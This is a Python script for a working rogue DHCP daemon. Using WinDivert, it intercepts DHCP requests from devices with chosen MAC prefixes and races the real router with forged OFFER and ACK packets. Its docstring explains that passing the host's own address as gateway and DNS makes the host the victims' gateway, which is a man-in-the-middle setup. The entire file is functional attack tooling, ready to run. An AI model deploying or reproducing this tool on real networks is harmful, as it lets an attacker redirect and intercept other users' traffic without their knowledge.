#!/usr/bin/env python3
"""Long-lived DHCP race daemon with a mode file.

Modes (edit --mode-file):
  pass        : forward everything (normal network)
  drop        : answer target DISCOVER locally (note: router still sees its own copy - useless for winning)
  unicast     : answer target DISCOVER with an L2 unicast OFFER delivered via a static ARP neighbor
  stop        : exit

Neutral OFFER by default: gateway = real router, DNS = public -> winning is safe.
For the real test pass --router 192.168.0.103 --dns 192.168.0.103 to hand out the PC as gateway.
"""
import argparse
import socket
import struct
import sys
import threading
import time

try:
    import pydivert
except Exception as e:
    print("NEED_PYDIVERT: %r" % (e,), flush=True)
    sys.exit(2)

MAGIC = b"\x63\x82\x53\x63"


def mac_str(b):
    return ":".join("%02x" % x for x in b)


def parse_dhcp(data):
    if len(data) < 240 or data[236:240] != MAGIC:
        return None
    hlen = data[2]
    xid = struct.unpack("!I", data[4:8])[0]
    flags = struct.unpack("!H", data[10:12])[0]
    chaddr = data[28:28 + hlen]
    opts = {}
    i = 240
    while i < len(data):
        c = data[i]
        if c == 255:
            break
        if c == 0:
            i += 1
            continue
        if i + 1 >= len(data):
            break
        ln = data[i + 1]
        opts[c] = opts.get(c, b"") + data[i + 2:i + 2 + ln]
        i += 2 + ln
    return dict(hlen=hlen, xid=xid, flags=flags, chaddr=chaddr, opts=opts, ciaddr=data[12:16])


def build_bootp(d, msg_type, yiaddr, server_ip, router, dns, mask, lease):
    hlen = d["hlen"]
    p = struct.pack("!BBBBIHH", 2, 1, hlen, 0, d["xid"], 0, d["flags"])
    p += b"\x00" * 4 + socket.inet_aton(yiaddr) + socket.inet_aton(server_ip) + b"\x00" * 4
    p += d["chaddr"] + b"\x00" * (16 - hlen) + b"\x00" * 64 + b"\x00" * 128 + MAGIC
    def o(c, v):
        return bytes([c, len(v)]) + v
    p += o(53, bytes([msg_type])) + o(54, socket.inet_aton(server_ip))
    p += o(51, struct.pack("!I", lease)) + o(1, socket.inet_aton(mask))
    p += o(3, socket.inet_aton(router)) + o(6, socket.inet_aton(dns)) + b"\xff"
    return p


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--src-ip", required=True)
    ap.add_argument("--router", default="192.168.0.1")
    ap.add_argument("--dns", default="223.5.5.5")
    ap.add_argument("--mask", default="255.255.255.0")
    ap.add_argument("--pool-start", type=int, default=240)
    ap.add_argument("--pool-end", type=int, default=240)
    ap.add_argument("--lease", type=int, default=300)
    ap.add_argument("--mac-prefix", default="e8a0cd")
    ap.add_argument("--mode-file", required=True)
    ap.add_argument("--log", required=True)
    ap.add_argument("--daemon-seconds", type=int, default=7200)
    args = ap.parse_args()

    logf = open(args.log, "a", encoding="utf-8")

    def log(s):
        line = "[%s] %s" % (time.strftime("%H:%M:%S"), s)
        print(line, flush=True)
        logf.write(line + "\n")
        logf.flush()

    prefixes = [p.replace(":", "").lower() for p in args.mac_prefix.split(",") if p]
    pool = ["192.168.0.%d" % i for i in range(args.pool_start, args.pool_end + 1)]
    idx = 0
    mode = {"value": "pass"}
    stop = {"value": False}

    def mode_reader():
        last = None
        while not stop["value"]:
            try:
                with open(args.mode_file, "r", encoding="utf-8-sig") as f:
                    v = f.read().strip().splitlines()[0].strip()
                if v != last:
                    last = v
                    mode["value"] = v
                    log("MODE_CHANGED -> %s" % v)
                    if v == "stop":
                        stop["value"] = True
            except Exception:
                pass
            time.sleep(0.5)

    sender = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sender.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    sender.setsockopt(socket.SOL_SOCKET, socket.SO_BROADCAST, 1)
    sender.bind((args.src_ip, 67))

    w = pydivert.WinDivert("udp.SrcPort == 68 and udp.DstPort == 67")
    w.open()
    log("DAEMON_START src=%s router=%s dns=%s lease=%ds mac_filter=%s" % (args.src_ip, args.router, args.dns, args.lease, args.mac_prefix))
    threading.Thread(target=mode_reader, daemon=True).start()

    deadline = time.time() + args.daemon_seconds
    wins = losses = 0
    while time.time() < deadline and not stop["value"]:
        try:
            pkt = w.recv()
        except Exception as e:
            if stop["value"]:
                break
            log("RECV_ERR %r" % (e,))
            time.sleep(0.2)
            continue
        try:
            if not pkt.ipv4 or not pkt.udp:
                w.send(pkt)
                continue
            d = parse_dhcp(bytes(pkt.payload))
            if not d:
                w.send(pkt)
                continue
            mt = d["opts"].get(53, b"\x00")[0]
            cmac = mac_str(d["chaddr"])
            flat = cmac.replace(":", "").lower()
            target = any(flat.startswith(p) for p in prefixes)
            m = mode["value"]
            ciaddr = socket.inet_ntoa(d["ciaddr"])
            if mt == 1 and target and m == "unicast":
                offered = pool[idx % len(pool)]
                idx += 1
                bootp = build_bootp(d, 2, offered, args.src_ip, args.router, args.dns, args.mask, args.lease)
                sender.sendto(bootp, (offered, 68))
                log("OFFER %s -> %s (unicast)" % (offered, cmac))
                w.send(pkt)
                continue
            if mt == 1 and target and m in ("drop", "hold"):
                offered = pool[idx % len(pool)]
                idx += 1
                bootp = build_bootp(d, 2, offered, args.src_ip, args.router, args.dns, args.mask, args.lease)
                sender.sendto(bootp, ("255.255.255.255", 68))
                log("OFFER %s -> %s (broadcast, local copy dropped)" % (offered, cmac))
                continue
            if mt == 3 and target:
                sid = socket.inet_ntoa(d["opts"].get(54, b"\x00\x00\x00\x00")) if 54 in d["opts"] else None
                req = socket.inet_ntoa(d["opts"].get(50, b"\x00\x00\x00\x00")) if 50 in d["opts"] else None
                ours = (sid == args.src_ip) or (sid is None and ciaddr != "0.0.0.0")
                if ours:
                    yi = req if (req and req != "0.0.0.0") else ciaddr
                    ack = build_bootp(d, 5, yi, args.src_ip, args.router, args.dns, args.mask, args.lease)
                    sender.sendto(ack, (yi, 68))
                    wins += 1
                    log("WE WON/ACK %s -> %s (sid=%s ciaddr=%s)" % (yi, cmac, sid, ciaddr))
                else:
                    losses += 1
                    log("lost: REQUEST %s server_id=%s from %s ciaddr=%s" % (req, sid, cmac, ciaddr))
                w.send(pkt)
                continue
            w.send(pkt)
        except Exception as e:
            log("HANDLE_ERR %r" % (e,))
            try:
                w.send(pkt)
            except Exception:
                pass
    log("DAEMON_EXIT wins=%d losses=%d" % (wins, losses))
    try:
        w.close()
    except Exception:
        pass


if __name__ == "__main__":
    main()
